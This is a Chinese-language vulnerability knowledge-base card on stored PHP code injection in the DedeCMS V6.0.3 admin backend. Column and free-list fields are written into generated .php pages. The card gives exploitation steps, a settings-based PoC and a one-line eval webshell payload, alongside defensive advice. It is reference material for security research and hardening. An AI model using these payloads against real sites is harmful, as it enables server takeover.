---
id: web-php-rce-dedecms-v6-column-freelist-field-php-page
title: DedeCMS V6.0.3 后台栏目名/自由列表字段未过滤：生成的 .php 静态页写入恶意 PHP 代码
type: scenario
domain: web
path: web/php/rce
technique: dedecms-v6-generated-php-page-field-code-injection
tags:
- php
- dedecms
- cms
- rce
- stored
- file-write
- template
- backend
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V870
  verified_at: '2026-11-16T18:14:07+08:00'
  notes: 已对照原文图04-10核对：栏目名称与自由列表标题/关键字/描述写入生成的 .php 静态页，图06 引用已修正；未验证点：原文无 HTTP 访问执行截图，执行结论基于文件位于 web 根，confidence medium 已注明。
url: /docs/web/php/rce/web-php-rce-dedecms-v6-column-freelist-field-php-page/
draft: false
kb_aliases:
- DedeCMS V6 栏目名 getshell
- 自由列表 getshell
- 栏目名称 PHP 代码
- freelist 标题注入
- 生成静态页代码执行
- 后台栏目 RCE
---

## 一句话结论

DedeCMS V6.0.3 后台新建/编辑栏目和「自由列表管理」时，栏目名称、自由列表标题、关键字、列表描述等字段不做 PHP 标签过滤，生成静态页时这些值被原样写进生成文件；把生成文件的「默认页名称/目录默认页名称」设为 `.php`（如 `1111.php`），生成目录又位于 web 根下，访问生成页即执行注入的 `<?php ... ?>`。

## 原理

- **栏目路径**：网站栏目管理的「快速编辑窗口」里，`栏目名称` 可直接填 `<?php phpinfo()?>`，同时设置 `文件保存目录`（如 `{cmspath}/a/c`）和 `默认页的名称`（如 `1111.php`）。生成栏目静态列表页时，栏目名称被当作普通文本原样输出到页面模板中，于是生成的 `src/a/c/1111.php` 导航栏里出现 `<span><?php phpinfo()?></span>`；该文件是 `.php`，请求时其中 PHP 标签被执行。
- **自由列表路径**：`频道模型 → 自由列表管理 → 更改自由列表` 里，`自由列表标题`、`关键字`、`列表描述` 分别可填 `<?php echo 33333333;?>`、`<?php echo 11111;?>`、`<?php echo 2222222;?>`；设置 `列表HTML存放目录` 为 `{cmspath}/freelist/`、`目录默认页名称` 为 `111111111111.php` 后，生成文件的 `<title>` 和 `<meta name="keywords">` 中原样出现这些 PHP 代码。原文称「3 个位置都可 RCE」，即标题、关键字、描述三处字段。
- **为什么成立**：模板引擎把栏目/自由列表字段当 HTML 片段直接拼接进输出文件，未做 `htmlspecialchars` 或 PHP 标签剥离；而生成文件扩展名由后台表单的「默认页名称」决定，可以任意指定为 `.php`，生成目录又默认在站点根（`src` 即 web 根）之下，因此「字段内容 → 生成 .php 文件 → Web 服务器解析执行」形成完整代码执行链。
- 与直接写文件的 `article_template_rand.php` 不同，这里内容先入库、再经静态生成流程落盘，属于「后台字段存储 + 生成页触发」的二阶代码写入。

## 触发条件

- 已取得 DedeCMS V6 后台管理员会话，具备栏目管理/自由列表管理权限。
- 生成目录可写，且生成的静态页路径在 web 根内、`.php` 文件可被访问执行。
- 需要执行一次栏目/自由列表的「更新/生成」操作（或系统按计划生成），使恶意字段落进生成文件。

## 利用步骤

1. 后台「网站栏目管理 → 增加顶级栏目/快速编辑」，栏目名称填 `<?php phpinfo()?>`，文件保存目录填 `{cmspath}/a/c`，默认页名称填 `1111.php`，保存。
2. 触发栏目静态页生成/更新，确认生成 `/a/c/1111.php`（原文在 IDE 中打开该文件，导航链接文本处即为注入的 PHP 代码）。
3. 浏览器访问 `http://target/a/c/1111.php`，其中 `<?php phpinfo()?>` 被执行；换成一句话 `<?php @eval($_POST[1]);?>` 即得 WebShell。
4. 自由列表：`频道模型 → 自由列表管理 → 更改自由列表`，标题/关键字/列表描述分别填 PHP 代码，列表HTML存放目录填 `{cmspath}/freelist/`，目录默认页名称填 `111111111111.php`，保存并生成。
5. 访问 `http://target/freelist/111111111111.php` 执行。

## PoC

原文为后台界面操作截图，未给出原始 HTTP 请求；配置即 PoC：

```
栏目名称:      <?php phpinfo()?>
文件保存目录:  {cmspath}/a/c
默认页名称:    1111.php
→ 生成文件: src/a/c/1111.php 含 <span><?php phpinfo()?></span>
→ 请求 /a/c/1111.php 执行

自由列表标题:     <?php echo 33333333;?>
关键字:           <?php echo 11111;?>
列表描述:         <?php echo 2222222;?>
列表HTML存放目录: {cmspath}/freelist/
目录默认页名称:   111111111111.php
→ 生成文件: src/freelist/111111111111.php 的 <title>/<meta keywords> 含上述代码
→ 请求 /freelist/111111111111.php 执行
```

## 变体与关联

- 同批卡 `web-php-rce-dedecms-v6-template-rand-string-mix-param-file-write`：后台参数直写 `data/*.php`，无需静态生成，属同类「后台可控文本落进可执行 .php」的另一入口。
- 旧版本 DedeCMS 的模板标签/单页文档/homepageset 等写文件链与本卡入口不同：那些是模板编译或文件覆盖，本卡是栏目/自由列表字段经静态生成落盘。
- 若生成目录禁止 PHP 执行，可退化为「生成 .htm 再结合文件包含」等二次利用；原文未展开。

## 检测与防御

- 生成静态页时对栏目名称、标题、关键字、描述等字段做 HTML 转义并剥离 `<?` 标签；禁止把用户可控字段原样拼进 PHP 文件。
- 生成文件的文件名/扩展名由后台白名单控制，不允许任意 `.php` 默认页名称；生成目录限制在非可执行目录或统一处理 `*.php` 请求。
- 后台栏目/自由列表操作加 CSRF 与操作审计，权限最小化。

## 参考验证要点

- 原文图 04：生成的 `src/a/c/1111.php` 导航中 `<span><?php phpinfo()?></span>`。
- 原文图 06：栏目快速编辑窗口，栏目名称 `<?php phpinfo()?>`、文件保存目录 `{cmspath}/a/c`、默认页名称 `1111.php`（图 05 为同窗口把默认页设为 `2.php` 的对照操作）。
- 原文图 08：自由列表管理表单，标题/关键字/列表描述三处均填 PHP 代码，列表HTML存放目录 `{cmspath}/freelist/`、目录默认页名称 `111111111111.php`。
- 原文图 09/10：图 09 为生成的 `src/freelist/111111111111.php` 源码，`<title>`、`<meta name="keywords">` 原样包含 PHP 代码；图 10 为蚁剑文件管理列出 `src/freelist/` 下存在该文件。
- 原文未展示访问生成页返回 phpinfo 的 HTTP 截图，执行结论基于 `.php` 文件位于 web 根且含 PHP 标签；confidence 标 medium。
